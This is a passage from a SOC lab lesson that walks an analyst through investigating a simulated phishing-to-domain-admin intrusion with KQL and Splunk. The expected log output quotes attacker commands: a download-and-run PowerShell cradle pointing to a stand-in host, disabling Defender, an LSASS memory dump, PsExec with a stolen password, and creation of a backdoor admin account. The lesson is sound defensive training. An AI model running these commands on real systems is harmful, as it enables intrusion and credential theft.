# Lesson 15 - Capstone: respond to the whole day and write the incident report

It is the morning after. Overnight and during the day, three SIEMs raised alerts at Meridian Freight, and
nobody worked them. Your lead wants answers to four questions by noon: **What happened? Is it still
happening? What did we lose? What do we do now?** In this lesson you work the scenario day end to end
like an on-call analyst: prioritise the queue, scope three incidents across every data source, decide
on containment, and write an incident report someone could act on. This is the story to tell in an
interview.

## What you'll learn

- How to run an investigation along the **NIST SP 800-61 Rev. 3** incident response model
- How to turn a queue of alerts into incidents, and decide which one to work first
- How to reconstruct a full attack chain (phishing to domain admin to exfiltration) from email, endpoint,
  Windows, network and cloud logs, in SPL and KQL
- How to scope an incident: hosts, accounts, data, infrastructure, and what was checked and found clean
- How to plan containment, eradication and recovery, and which actions must happen together
- How to write a complete incident report with a timeline, IOCs, ATT&CK mapping and lessons learned

## Tools

- PowerShell, in the folder `C:\Users\omara\soc-lab`, and the lab launcher `.\lab`
- Splunk http://localhost:8000 (`admin` / `SocLab!2026`, time picker **All time**)
- The KQL console http://localhost:5000/kql and the SOAR http://localhost:5000
- Wazuh dashboard https://localhost:8443 (`admin` / `SecretPassword`)
- VS Code, opened from PowerShell with `code <file>`
- Templates: [incident report](../docs/templates/incident-report.md) and
  [triage checklist](../docs/templates/triage-checklist.md) (keep the checklist open while you work)
- Background: [scenario briefing](../docs/scenario-briefing.md), [cheat sheets](../docs/cheatsheets/),
  [NIST SP 800-61 Rev. 3](https://csrc.nist.gov/pubs/sp/800/61/r3/final)

## Time

4-6 hours. Do **not** run `.\lab facts` or open `data\out\scenario.json` until you have written your
report: they contain the answers (step 15 uses them to check your work).

## Before you start

1. Open **PowerShell** and start the lesson. Every `.\lab` command in this lesson is typed here:

   ```powershell
   cd C:\Users\omara\soc-lab
   .\lab lesson start 15
   ```

   `.\lab lesson start 15` starts what this lesson needs: **Splunk**, the **KQL engine with the Sentinel
   incidents** already created by the analytics rules, **Wazuh** with the scenario's alerts, and the
   **SOAR** with an empty case queue. It stops anything else to save memory. This is the heaviest lesson;
   the first start can take 10 minutes. Wait until it prints **Ready** followed by the URLs.

2. Check what is running, in the same PowerShell window:

   ```powershell
   .\lab status
   ```

   You want `soclab-splunk`, `soclab-kusto`, `soclab-soar` and the three `soclab-wazuh-...` containers with
   `Up` next to them.

3. Open the report template in VS Code so you can fill it in as you go. It is copied to your Documents
   folder, outside the lab's Git repository:

   ```powershell
   Copy-Item docs\templates\incident-report.md $HOME\Documents\INC-2026-1209-report.md
   code $HOME\Documents\INC-2026-1209-report.md
   ```

## New words

| Word | Meaning |
|---|---|
| **Incident** | One attack (or suspected attack) that needs a coordinated response. Many alerts and cases can belong to one incident. |
| **NIST SP 800-61 Rev. 3** | The US standard guide to incident response (2025). It organises response around the NIST Cybersecurity Framework 2.0 functions. |
| **CSF 2.0 functions** | Govern, Identify, Protect (before an incident), Detect, Respond, Recover (during and after), with Improvement throughout. |
| **Dwell time** | How long the attacker was inside before anyone detected (or responded to) them. |
| **Scope** | Everything affected: hosts, accounts, data, infrastructure. And what you checked and found clean. |
| **IOC** | Indicator of compromise: an IP, domain, hash, file path, account or registry key that marks attacker activity. |
| **TTP** | Tactics, techniques and procedures: *how* the attacker works (the ATT&CK view). |
| **Containment / eradication / recovery** | Stop the damage / remove the attacker and their footholds / return to normal, safely. |
| **krbtgt** | The Active Directory account whose key signs every Kerberos ticket. After a domain compromise it is reset twice. |
| **BEC** | Business email compromise: fraud sent from a real, hijacked mailbox. |
| **Legacy authentication** | Old sign-in protocols (SMTP AUTH, IMAP, POP) that send a password and **cannot do MFA**. |
| **TLP** | Traffic Light Protocol: a label saying who may receive a report (TLP:AMBER = your organisation, need-to-know). |

## How this lesson follows NIST SP 800-61 Rev. 3

Rev. 3 replaces the old four-phase cycle with the six **CSF 2.0 functions**. **Govern, Identify and
Protect** are the preparation that happens before an incident: in this lab, the log sources, the
detections (lessons 02-11), the SOAR playbooks (12) and the tests (14). The incident itself is handled with:

| Function / category | What it means here | Steps |
|---|---|---|
| **Detect** - DE.CM continuous monitoring, DE.AE adverse event analysis | Alerts arrive; you triage them and decide they are incidents | 1-2 |
| **Respond** - RS.MA incident management | Prioritise, assign, decide what to work first | 2 |
| **Respond** - RS.AN incident analysis | Reconstruct what happened, scope it, find the root cause | 3-12 |
| **Respond** - RS.MI incident mitigation | Contain and eradicate | 13 |
| **Recover** - RC.RP recovery plan execution, RC.CO recovery communication | Restore safely, tell people | 13, 15 |
| **Respond** - RS.CO reporting and communication | The incident report | 15 |
| **Identify** - ID.IM improvement | Lessons learned that change Protect and Detect | 14 |

The three incidents you will find are called **INC-A** (WS-FIN-07, the big one), **INC-B** (the web server
WEB-01) and **INC-C** (an Entra ID mailbox).

---

## Phase: Detect and triage (DE.CM, DE.AE, RS.MA)

### Step 1 - Fill the queue and find the first alert

**The idea.** Detection is only half of "detect": someone has to *see* the alert. The earliest alert tells
you when the organisation **could** have known, which is the start of the response clock. Comparing it
with the first malicious event gives the **dwell time**.

**What we're going to do.** Send the Splunk and Sentinel alerts into the SOAR, then list the Defender alerts
in time order to find the very first one.

**Do it.** In PowerShell, in `C:\Users\omara\soc-lab` (about 2 and 3 minutes):

```powershell
.\lab alerts splunk
.\lab alerts sentinel
```

Then, in the KQL console (http://localhost:5000/kql):

```kql
AlertInfo
| project Timestamp, Title, Severity, DetectionSource, AttackTechniques
| order by Timestamp asc
```
<!-- expect: Suspicious PowerShell command line; 09:31:50; Possible credential dumping via comsvcs.dll; Event log was cleared -->

**What you should see.** `Ran 21 Splunk alerts; 21 found events and fired their webhook to the SOAR.`, 26
incident lines from Sentinel, and on http://localhost:5000 about **15 cases**, the same queue as lesson 12
step 1. The KQL query:

```text
Timestamp             Title                                                        Severity  DetectionSource  AttackTechniques
2026-12-09T09:31:50Z  Suspicious PowerShell command line                           Medium    EDR              ["T1059.001", "T1027"]
2026-12-09T10:11:45Z  Attempt to turn off Microsoft Defender Antivirus protection  Medium    EDR              ["T1685"]
2026-12-09T10:15:12Z  Possible credential dumping via comsvcs.dll                  High      EDR              ["T1003.001"]
2026-12-09T10:38:32Z  Suspicious service installation (PsExec)                     Medium    EDR              ["T1021.002", "T1569.002"]
2026-12-09T11:55:55Z  Event log was cleared                                        Medium    EDR              ["T1685.005"]
2026-12-09T14:02:11Z  PUA: Bundled software detected (CouponFinder)                Low       EDR              []
```

(All dates in this lesson show the scenario day as `2026-12-09`; yours is the day before you generated
the data. Times are UTC and the same for everyone.)

**What just happened.** Defender for Endpoint (EDR) raised "Suspicious PowerShell command line" at
**09:31:50**, ten seconds after the malicious PowerShell ran. Four more alerts followed during the morning.
Nobody responded during the day. The `.\lab alerts sentinel` command also wrote a second copy of every
Sentinel incident into `SecurityIncident` (the lesson start had already created one set); that does not
matter for this lesson. Wazuh's alerts are in its own dashboard (https://localhost:8443), and they
confirm the same story: rules 100110 (Office spawned a shell), 100111/100130 (LSASS), 100150 (Domain
Admins change), 100141 (DNS tunnel), 5763/40112 (SSH brute force, then success) and 100210 (webshell commands).

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| `.\lab alerts splunk` / `.\lab alerts sentinel` | Fire every Splunk alert and Sentinel analytics rule once into the SOAR (lesson 12). |
| `AlertInfo` | Defender XDR's alert table: one row per alert. |
| `project Timestamp, Title, Severity, DetectionSource, AttackTechniques` | The columns to show. `DetectionSource` = which Defender component (EDR = endpoint detection and response). |
| `order by Timestamp asc` | Oldest first, so the first row is the first alert. |

**How this leads to the next step.** You have 15 cases and six Defender alerts. Before investigating any of
them, decide which incident they belong to and what to work first.

---

### Step 2 - Prioritise: cases into incidents

**The idea.** A queue sorted by severity is not a plan. You group cases into **incidents** and rank the
incidents by four questions: **privilege** gained, **data** at risk, is the attacker **still active**, and
how many **assets** are involved. Use the [triage checklist](../docs/templates/triage-checklist.md) for each case.

**What we're going to do.** Look at the case queue and the Sentinel incidents by severity, then group and rank.

**Do it.** In the browser, open http://localhost:5000 and read the titles, the **Grouped by** keys
and the hosts and IPs in each case. Optionally, look at the Sentinel incidents by severity in the KQL
console (this query depends on the incidents the lesson start created, so it is not part of the lab's
automatic tests):

```kql norun
SecurityIncident
| summarize Incidents = count() by Severity
| order by Incidents desc
```

**What you should see.** The 15 cases fall into three groups (titles shortened):

```text
WS-FIN-07, SRV-FILE-01, DC01, 203.0.113.x:
  Domain Controller or Trust Discovery with nltest (19 alerts, WS-FIN-07)    Domain Admins Group Enumeration (SRV-FILE-01)
  Member Added to a Privileged ... Group (DC01)                              Office Application Spawning a Shell (WS-FIN-07)
  Connection to a threat-intelligence domain (QuillBeacon C2)                3 x DNS tunnelling cases (SRV-FILE-01)
  Possible beaconing (C2 + Teams)                                            Suricata high-severity network alerts
  PsExec Service Installed (WS-SALES-11)  <- IT work, closed in lesson 12
WEB-01, 198.51.100.23 / .200:
  SSH Brute Force (20+ failures ...)    Webshell Command Passed in URL Parameter    Nikto Web Vulnerability Scanner
Entra ID, 198.51.100.77:
  Password spray against Entra ID from a single IP (2 alerts)
```

The incidents query, run after the lesson start and step 1, shows two copies of each incident:

```text
Severity  Incidents
High      34
Medium    18
```

**What just happened.** Three incidents, ranked:

1. **INC-A (WS-FIN-07, then SRV-FILE-01 and DC01) first.** Domain-admin level access (an IT admin's
   password and a new Domain Admin account), Finance data at risk, the C2 still beaconing at the end of the
   day, three hosts. Biggest and still active.
2. **INC-B (WEB-01) second.** An internet-facing server with a webshell and a downloaded cryptominer: root on
   a server, but one host, and the attacker's IP is easy to block.
3. **INC-C (Entra ID, a.okafor) third.** One mailbox through legacy authentication. Serious (internal
   phishing, invoice fraud), but quick to contain: disable, revoke sessions, block legacy auth.

The Teams "beaconing" and the IT admin's PsExec are not incidents (lesson 12, step 10).

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| `SecurityIncident` | Sentinel's incident table (filled by `lab sentinel` / `lab alerts sentinel`). |
| `summarize Incidents = count() by Severity` | How many incidents per severity. |
| `order by Incidents desc` | Biggest group first. |
| `kql norun` | Shown here, not run by the automatic tests (lesson 14, step 9 explains why). |

**How this leads to the next step.** Work INC-A first, from the very beginning: how did the attacker get in?

---

## Phase: Respond - incident analysis (RS.AN), INC-A

### Step 3 - INC-A initial access: the phishing email

**The idea.** Most intrusions start with an email. You need the sender, the sending IP, the subject, the
attachment and its hash, and **every** recipient: one person opening it is the incident; the others are
the scope.

**What we're going to do.** Join the email attachment table with the email table to list every delivery of
the macro-enabled attachment.

**Do it.** In the KQL console (http://localhost:5000/kql):

```kql
EmailAttachmentInfo
| where FileName endswith ".xlsm"
| join kind=inner (EmailEvents | project NetworkMessageId, RecipientEmailAddress, DeliveryAction, DeliveryLocation, Subject, SenderIPv4) on NetworkMessageId, RecipientEmailAddress
| project Timestamp, SenderFromAddress, SenderIPv4, RecipientEmailAddress, DeliveryAction, DeliveryLocation, FileName, SHA256
```
<!-- expect: payroll-notice@meridian-freight-hr.test; 198.51.100.140; Junked; l.moreau@meridianfreight.com; f709218d3ab670365d9e7c79e7f2bd05a194150b3c5e2e44855c3ef51c89bdf0 -->

**What you should see.** (SHA256 column left out here.)

```text
Timestamp               SenderFromAddress                        SenderIPv4      RecipientEmailAddress            DeliveryAction  DeliveryLocation  FileName
2026-12-09T09:12:07Z    payroll-notice@meridian-freight-hr.test  198.51.100.140  j.harlow@meridianfreight.com     Delivered       Inbox/folder      Q4_Payroll_Adjustment.xlsm
2026-12-09T09:12:07.8Z  payroll-notice@meridian-freight-hr.test  198.51.100.140  p.nakamura@meridianfreight.com   Delivered       Inbox/folder      Q4_Payroll_Adjustment.xlsm
2026-12-09T09:12:08.6Z  payroll-notice@meridian-freight-hr.test  198.51.100.140  d.whitfield@meridianfreight.com  Delivered       Inbox/folder      Q4_Payroll_Adjustment.xlsm
2026-12-09T09:12:09.4Z  payroll-notice@meridian-freight-hr.test  198.51.100.140  s.ibrahim@meridianfreight.com    Delivered       Inbox/folder      Q4_Payroll_Adjustment.xlsm
2026-12-09T09:12:10.2Z  payroll-notice@meridian-freight-hr.test  198.51.100.140  l.moreau@meridianfreight.com     Junked          Junk folder       Q4_Payroll_Adjustment.xlsm
```

**What just happened.** At **09:12:07** `payroll-notice@meridian-freight-hr.test` (sending IP
198.51.100.140; a look-alike of the real domain `meridianfreight.com`) sent `Q4_Payroll_Adjustment.xlsm`
(SHA256 `f709218d...89bdf0`), subject "ACTION REQUIRED: Q4 Payroll Adjustment - review before Friday", to
**five** Finance and HR users. Four got it in their **Inbox**; l.moreau's copy went to **Junk**.

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| `EmailAttachmentInfo` | One row per attachment per recipient: file name, type, SHA256. |
| `where FileName endswith ".xlsm"` | Macro-enabled Excel files only. |
| `join kind=inner (EmailEvents \| project ...)` | Adds delivery details from the email table. `inner` keeps only matching rows. |
| `on NetworkMessageId, RecipientEmailAddress` | Match the same message **and** the same recipient. |
| `DeliveryAction` / `DeliveryLocation` | Delivered or Junked; which folder. |
| `project ...` | The columns for the report. |

**How this leads to the next step.** Five people received it. Who opened it, and what did it run?

---

### Step 4 - INC-A execution: who opened it, and what ran

**The idea.** On the endpoint, opening an attachment leaves a process: Excel started with the file name on
its command line. Following the **parent-child chain** from there shows what the macro did. Anything
encoded must be decoded before you judge it.

**What we're going to do.** Find every device where the file was opened, follow the process chain on
WS-FIN-07 in Splunk, and decode the PowerShell.

**Do it.** In the KQL console:

```kql
DeviceProcessEvents
| where ProcessCommandLine has "Q4_Payroll_Adjustment.xlsm"
| summarize Opened = min(Timestamp) by DeviceName, AccountName, FileName
```
<!-- expect: ws-fin-07.meridian.local; j.harlow; EXCEL.EXE -->

In Splunk (search bar, **All time**):

```spl
index=sysmon Computer="WS-FIN-07*" EventID=1 (ParentImage="*\\EXCEL.EXE" OR ParentImage="*\\OUTLOOK.EXE" OR Image="*\\msteamsupd.exe")
| table _time ParentImage Image CommandLine
| sort _time
```
<!-- expect: OUTLOOK.EXE; EXCEL.EXE; cmd.exe /c powershell -nop -w hidden -enc; msteamsupd.exe; fodhelper.exe -->

And decode the command, in the KQL console:

```kql
DeviceProcessEvents
| where DeviceName startswith "ws-fin-07" and InitiatingProcessFileName =~ "excel.exe" and ProcessCommandLine has "-enc"
| extend Encoded = extract(@"-enc\s+(\S+)", 1, ProcessCommandLine)
| extend Decoded = replace_string(base64_decode_tostring(Encoded), "\u0000", "")
| project Timestamp, FileName, Decoded
```
<!-- expect: cmd.exe; IEX (New-Object Net.WebClient); files.dropzone-share.test/a.ps1 -->

**What you should see.**

```text
DeviceName                AccountName  FileName   Opened
ws-fin-07.meridian.local  j.harlow     EXCEL.EXE  2026-12-09T09:31:22Z
```

Splunk (paths shortened):

```text
_time         ParentImage     Image            CommandLine
09:09:34.628  ...\EXCEL.EXE   splwow64.exe     C:\Windows\splwow64.exe 12288
09:31:22.000  ...\OUTLOOK.EXE ...\EXCEL.EXE    "...\EXCEL.EXE" ...Q4_Payroll_Adjustment.xlsm
09:31:40.000  ...\EXCEL.EXE   cmd.exe          C:\Windows\System32\cmd.exe /c powershell -nop -w hidden -enc SQBFAFgA...
09:32:03.000  ...\powershell.exe  ...\Teams\update\msteamsupd.exe  "...\msteamsupd.exe"
10:10:22.300  ...\fodhelper.exe   ...\Teams\update\msteamsupd.exe  "...\msteamsupd.exe"
13:40:20.580  ...\EXCEL.EXE   splwow64.exe     ...
```

Decoded:

```text
Timestamp             FileName  Decoded
2026-12-09T09:31:40Z  cmd.exe   IEX (New-Object Net.WebClient).DownloadString('http://files.dropzone-share.test/a.ps1')
```

**What just happened.** Only **j.harlow on WS-FIN-07** opened the file, at **09:31:22**, from Outlook. The
chain: `OUTLOOK.EXE -> EXCEL.EXE (09:31:22) -> cmd.exe /c powershell -nop -w hidden -enc ... (09:31:40) ->
powershell.exe -> msteamsupd.exe (09:32:03)`. The decoded command downloads and runs a second-stage script
from `files.dropzone-share.test`. The `splwow64.exe` children of Excel are printing: benign. The last row
is interesting: at 10:10 `fodhelper.exe` started the implant again. Step 6 explains why.

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| `where ProcessCommandLine has "Q4_Payroll_Adjustment.xlsm"` | Processes started with the attachment's name: Excel opening it. |
| `summarize Opened = min(Timestamp) by DeviceName, AccountName, FileName` | First time it was opened, per device and user. |
| `Computer="WS-FIN-07*" EventID=1` | Sysmon process creation on WS-FIN-07. |
| `(ParentImage="*\\EXCEL.EXE" OR ... OR Image="*\\msteamsupd.exe")` | Children of Excel or Outlook, and every start of the implant. |
| `table ... \| sort _time` | The chain in time order. |
| `extract(...)`, `base64_decode_tostring(...)`, `replace_string(..., "\u0000", "")` | Cut out the base64, decode it, remove the UTF-16 null characters (lesson 13, step 9). |

**How this leads to the next step.** The implant is running. Attackers make sure it survives a reboot and
can call home.

---

### Step 5 - INC-A persistence and command-and-control

**The idea.** **Persistence** is how malware survives a reboot or logoff: Run keys and scheduled tasks are
the classics. **C2** (command and control) is how it receives orders; beacons are regular, and that
regularity is measurable.

**What we're going to do.** Find the Run key and the scheduled task, then measure the beacon interval.

**Do it.** In the KQL console:

```kql
DeviceRegistryEvents
| where DeviceName startswith "ws-fin-07" and RegistryKey has @"CurrentVersion\Run"
| project Timestamp, InitiatingProcessFileName, RegistryKey, RegistryValueName, RegistryValueData
```
<!-- expect: TeamsUpdater; msteamsupd.exe; OneDrive -->

```kql
SecurityEvent
| where EventID == 4698
| project TimeGenerated, Computer, SubjectUserName, TaskName
```
<!-- expect: OneDriveSync Health; j.harlow -->

In Splunk (**All time**):

```spl
index=sysmon EventID=3 Image="*\\msteamsupd.exe" DestinationIp=203.0.113.66
| sort 0 _time
| streamstats current=f last(_time) AS prev_time
| eval interval=_time-prev_time
| stats count avg(interval) AS avg_s stdev(interval) AS stdev_s
```
<!-- expect: 867 -->

**What you should see.**

```text
Timestamp             InitiatingProcessFileName  RegistryValueName  RegistryValueData
2026-12-09T08:03:22Z  OneDrive.exe               OneDrive           "C:\Users\j.harlow\AppData\Local\Microsoft\OneDrive\OneDrive.exe" ...
2026-12-09T09:31:52Z  powershell.exe             TeamsUpdater       C:\Users\j.harlow\AppData\Roaming\Microsoft\Teams\update\msteamsupd.exe

TimeGenerated         Computer                  SubjectUserName  TaskName
2026-12-09T09:31:56Z  WS-FIN-07.meridian.local  j.harlow         \Microsoft\Windows\OneDriveSync Health

count  avg_s              stdev_s
867    60.00983256363153  3.999461815144121
```

**What just happened.** Two persistence mechanisms, both disguised as Microsoft software: the Run value
**TeamsUpdater** (09:31:52, under `HKCU\...\CurrentVersion\Run`, pointing to the implant in
`AppData\Roaming\Microsoft\Teams\update\`) and the scheduled task **\Microsoft\Windows\OneDriveSync Health**
(09:31:55-56). The OneDrive Run value from 08:03 is legitimate. The C2: `msteamsupd.exe` connected to
**203.0.113.66** (`sync.cloudmetrics-api.test`) **867 times** from 09:32:05 to 23:58, on average every
**60 seconds** with a standard deviation of only 4 seconds (10 % jitter): a machine, not a person. Zeek
shows HTTP `POST /api/v2/telemetry` with the old user agent `Mozilla/4.0 (compatible; MSIE 8.0; Windows NT
6.1; Trident/4.0)`, and RITA scored it 0.994 (lesson 07).

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| `RegistryKey has @"CurrentVersion\Run"` | Run and RunOnce keys. `@"..."` keeps the backslash literal. |
| `EventID == 4698` | Windows Security: a scheduled task was created. |
| `EventID=3 Image="*\\msteamsupd.exe" DestinationIp=203.0.113.66` | Sysmon network connections from the implant to the C2. |
| `sort 0 _time` | Oldest first; `0` means "no limit" (sort keeps only 10,000 by default). |
| `streamstats current=f last(_time) AS prev_time` | For each event, the time of the previous event. |
| `eval interval=_time-prev_time` | Seconds since the previous beacon. |
| `stats count avg(interval) ... stdev(interval)` | How many, the average gap, and how regular (small stdev = machine-like). |

**How this leads to the next step.** The implant ran as j.harlow, a normal user. Yet later it did things
that need admin rights. How?

---

### Step 6 - INC-A privilege, defences and credentials

**The idea.** After getting in, attackers raise their **privilege**, switch off **defences**, and steal
**credentials** to move on. A credential is only stealable if it is on the machine: so also ask *why* an
admin's password was in this workstation's memory.

**What we're going to do.** Find the UAC bypass, the Defender tampering and the LSASS dump, then find who
had logged on to WS-FIN-07 with admin rights.

**Do it.** In the KQL console:

```kql
DeviceProcessEvents
| where ProcessCommandLine has "MiniDump" or ProcessCommandLine has "Set-MpPreference" or FileName =~ "fodhelper.exe"
| project Timestamp, DeviceName, AccountName, ProcessIntegrityLevel, FileName, ProcessCommandLine
| order by Timestamp asc
```
<!-- expect: fodhelper.exe; Set-MpPreference -DisableRealtimeMonitoring; MiniDump 724; High -->

```kql
SecurityEvent
| where EventID == 4624 and LogonType == 10
| project TimeGenerated, Computer, TargetUserName, IpAddress, WorkstationName, ElevatedToken
```
<!-- expect: m.reyes; WS-FIN-07.meridian.local; WS-IT-01 -->

**What you should see.** (Command lines shortened.)

```text
Timestamp               AccountName  ProcessIntegrityLevel  FileName        ProcessCommandLine
2026-12-09T10:10:21.5Z  j.harlow     Medium                 fodhelper.exe   fodhelper.exe
2026-12-09T10:11:40Z    j.harlow     High                   powershell.exe  ...powershell.exe" -c "Set-MpPreference -DisableRealtimeMonitoring $true; Add-MpPreference -ExclusionPath C:\Users\Public"
2026-12-09T10:15:03Z    j.harlow     High                   cmd.exe         ...cmd.exe /c rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 724 C:\Users\Public\lsass.dmp full
2026-12-09T10:15:03.3Z  j.harlow     High                   rundll32.exe    rundll32.exe  C:\Windows\System32\comsvcs.dll, MiniDump 724 C:\Users\Public\lsass.dmp full

TimeGenerated         Computer                  TargetUserName  IpAddress    WorkstationName  ElevatedToken
2026-12-09T08:47:05Z  WS-FIN-07.meridian.local  m.reyes         10.10.20.11  WS-IT-01         %%1842
```

**What just happened.**

- **Privilege (10:10):** j.harlow is a local admin, but the implant ran at Medium integrity. At 10:10:20 it
  wrote the `ms-settings\Shell\Open\command` registry key (and deleted it at 10:10:24), and `fodhelper.exe`,
  a Windows program that starts elevated without a prompt, read that key and started a **High**-integrity
  copy of the implant: a **UAC bypass**.
- **Defences (10:11:40):** `Set-MpPreference -DisableRealtimeMonitoring $true` and an exclusion for
  `C:\Users\Public`. Defender logged event 5001 at 10:11:41 and alerted at 10:11:45.
- **Credentials (10:15:03):** `rundll32 comsvcs.dll, MiniDump 724 ... lsass.dmp full` dumped the memory of
  LSASS (PID 724), the process that holds logon credentials. The 3.2 MB dump was uploaded to the C2 at
  10:16:31 (`POST /api/v2/upload`) and deleted at 10:20:02.
- **Why an admin password?** At **08:47:05** IT admin **m.reyes** connected to WS-FIN-07 by **RDP** (logon
  type 10) from WS-IT-01, with an elevated token (`%%1842` = Yes). His credentials stayed in that
  workstation's LSASS for the attacker to dump an hour and a half later.

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| `has "MiniDump" or has "Set-MpPreference" or FileName =~ "fodhelper.exe"` | Three behaviours in one query: LSASS dump, Defender tampering, the UAC-bypass helper. |
| `ProcessIntegrityLevel` | Medium = normal user; High = elevated admin. The jump from Medium to High is the bypass. |
| `EventID == 4624 and LogonType == 10` | Successful logons of type 10 = RemoteInteractive (RDP). |
| `IpAddress`, `WorkstationName` | Where the RDP session came from. |
| `ElevatedToken` | `%%1842` = the session had full admin rights; `%%1843` = it did not. |

**How this leads to the next step.** The attacker now has a domain admin's password. Where did they use it?

---

### Step 7 - INC-A lateral movement

**The idea.** **Lateral movement** is going from the first host to others. PsExec is the classic tool: it
copies a service to the target over SMB (`ADMIN$`) and runs commands as SYSTEM. Attackers rename it, but
the file's embedded **original name** gives it away. Every hop leaves a pair of Windows events: **4648**
(explicit credentials used) on the source and **4624** (logon) on the target.

**What we're going to do.** Find the renamed PsExec and the logons it caused.

**Do it.** In the KQL console:

```kql
DeviceProcessEvents
| where ProcessVersionInfoOriginalFileName =~ "psexec.c"
| project Timestamp, DeviceName, AccountName, FolderPath, ProcessCommandLine
```
<!-- expect: pe.exe; Summer2026!; SRV-FILE-01; PsExec.exe -->

```kql
SecurityEvent
| where EventID in (4624, 4648) and (TargetUserName == "m.reyes" or SubjectUserName == "j.harlow")
| where EventID == 4648 or AuthenticationPackageName == "NTLM"
| project TimeGenerated, Computer, EventID, SubjectUserName, TargetUserName, LogonType, IpAddress, WorkstationName, AuthenticationPackageName
| order by TimeGenerated asc
```
<!-- expect: 4648; SRV-FILE-01.meridian.local; 10.10.20.57; NTLM -->

**What you should see.**

```text
Timestamp             DeviceName                AccountName  FolderPath                             ProcessCommandLine
2026-12-09T10:38:12Z  ws-fin-07.meridian.local  j.harlow     C:\Users\Public\pe.exe                 C:\Users\Public\pe.exe \\SRV-FILE-01 -accepteula -u MERIDIAN\m.reyes -p Summer2026! -s cmd.exe
2026-12-09T15:20:11Z  ws-it-01.meridian.local   m.reyes      C:\Tools\SysinternalsSuite\PsExec.exe  C:\Tools\SysinternalsSuite\PsExec.exe \\WS-SALES-11 -s cmd /c gpupdate /force

TimeGenerated           Computer                    EventID  SubjectUserName  TargetUserName  LogonType  IpAddress    WorkstationName  AuthenticationPackageName
2026-12-09T10:38:12.2Z  WS-FIN-07.meridian.local    4648     j.harlow         m.reyes                    10.10.10.20
2026-12-09T10:38:12.4Z  SRV-FILE-01.meridian.local  4624     -                m.reyes         3          10.10.20.57  WS-FIN-07        NTLM
2026-12-09T15:20:11.4Z  WS-SALES-11.meridian.local  4624     -                m.reyes         3          10.10.20.11  WS-IT-01         NTLM
```

**What just happened.** At **10:36:50** the attacker dropped `pe.exe` (PsExec, original name `psexec.c`) in
`C:\Users\Public` (it came through the C2: `GET /api/v2/res/pe`). At **10:38:12** they ran
`pe.exe \\SRV-FILE-01 -u MERIDIAN\m.reyes -p Summer2026! -s cmd.exe`: the stolen password, in clear text,
on the command line. WS-FIN-07 logged **4648** (j.harlow's session used m.reyes' credentials towards
10.10.10.20), SRV-FILE-01 logged **4624** type 3 (network), NTLM, from 10.10.20.57, and the PSEXESVC service
was installed there (event 7045, 10:38:13) giving a SYSTEM shell. The 15:20 rows are m.reyes' own,
legitimate PsExec to WS-SALES-11 (lesson 12, step 10).

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| `ProcessVersionInfoOriginalFileName =~ "psexec.c"` | The name compiled into the file: survives renaming. |
| `EventID in (4624, 4648)` | 4624 = logon on the target; 4648 = a process used explicit credentials (on the source). |
| `TargetUserName == "m.reyes" or SubjectUserName == "j.harlow"` | Logons *as* m.reyes, or j.harlow's session using someone else's credentials. |
| `where EventID == 4648 or AuthenticationPackageName == "NTLM"` | Keep all 4648s, and only the NTLM network logons (PsExec with a password uses NTLM). |
| `LogonType` 3 | Network logon (SMB, PsExec). |

**How this leads to the next step.** The attacker has a SYSTEM shell on the Finance file server. What did
they do with it?

---

### Step 8 - INC-A objectives: backdoor, theft, clean-up

**The idea.** Everything before was a means to an end. The **objectives** here: keep access (a new Domain
Admin), take the data (archive and exfiltrate), and cover tracks (clear logs). Each leaves its own events.

**What we're going to do.** List account changes and log clearing, every command the attacker ran on
SRV-FILE-01, the DNS exfiltration, and the backdoor account in use.

**Do it.** In the KQL console, one query after the other:

```kql
SecurityEvent
| where EventID in (4720, 4728, 1102)
| project TimeGenerated, Computer, EventID, Activity, SubjectUserName, TargetUserName, MemberName
| order by TimeGenerated asc
```
<!-- expect: svc_bkp; Domain Admins; m.reyes; 1102; SRV-FILE-01.meridian.local -->

```kql
DeviceProcessEvents
| where DeviceName startswith "srv-file-01" and InitiatingProcessFileName in~ ("cmd.exe", "net.exe", "psexesvc.exe")
| project Timestamp, AccountName, InitiatingProcessFileName, FileName, ProcessCommandLine
| order by Timestamp asc
```
<!-- expect: net user svc_bkp; rar.exe; dnsx.ps1; wevtutil -->

```kql
DeviceEvents
| where ActionType == "DnsQueryResponse"
| extend Query = tostring(AdditionalFields.DnsQueryString)
| where Query endswith "exfil-dns.test"
| summarize Queries = count(), First = min(Timestamp), Last = max(Timestamp), Resolvers = make_set(RemoteIP) by DeviceName, InitiatingProcessFileName
```
<!-- expect: srv-file-01.meridian.local; 636; 203.0.113.53; powershell.exe -->

```kql
DeviceLogonEvents
| where AccountName in ("m.reyes", "svc_bkp") and ActionType == "LogonSuccess" and LogonType in ("Network", "RemoteInteractive")
| where isnotempty(RemoteIP) and RemoteIP != "10.10.20.11"
| project Timestamp, DeviceName, AccountName, LogonType, RemoteIP, RemoteDeviceName, IsLocalAdmin
```
<!-- expect: srv-file-01.meridian.local; dc01.meridian.local; svc_bkp; WS-FIN-07 -->

**What you should see.** (Trimmed.)

```text
TimeGenerated           Computer                    EventID  Activity                                      SubjectUserName  TargetUserName  MemberName
2026-12-09T10:52:31Z    DC01.meridian.local         4720     4720 - A user account was created.            m.reyes          svc_bkp
2026-12-09T10:52:45Z    DC01.meridian.local         4728     4728 - A member was added to a security-enab  m.reyes          Domain Admins   CN=svc_bkp,CN=Users,DC=meridian,DC=local
2026-12-09T11:55:40.4Z  SRV-FILE-01.meridian.local  1102     1102 - The audit log was cleared.             SRV-FILE-01$

Timestamp               AccountName  InitiatingProcessFileName  FileName        ProcessCommandLine
2026-12-09T10:38:13.9Z  system       PSEXESVC.exe               cmd.exe         cmd.exe
2026-12-09T10:52:30Z    system       cmd.exe                    net.exe         net user svc_bkp P@ssw0rd!2026 /add /domain
2026-12-09T10:52:44Z    system       cmd.exe                    net.exe         net group "Domain Admins" svc_bkp /add /domain
2026-12-09T11:05:10Z    system       cmd.exe                    rar.exe         "C:\Program Files\WinRAR\rar.exe" a -hp1qaz@WSX -r C:\PerfLogs\q4.rar D:\Shares\Finance\*
2026-12-09T11:20:00Z    system       cmd.exe                    powershell.exe  powershell.exe -nop -w hidden -ep bypass -File C:\PerfLogs\dnsx.ps1 ...
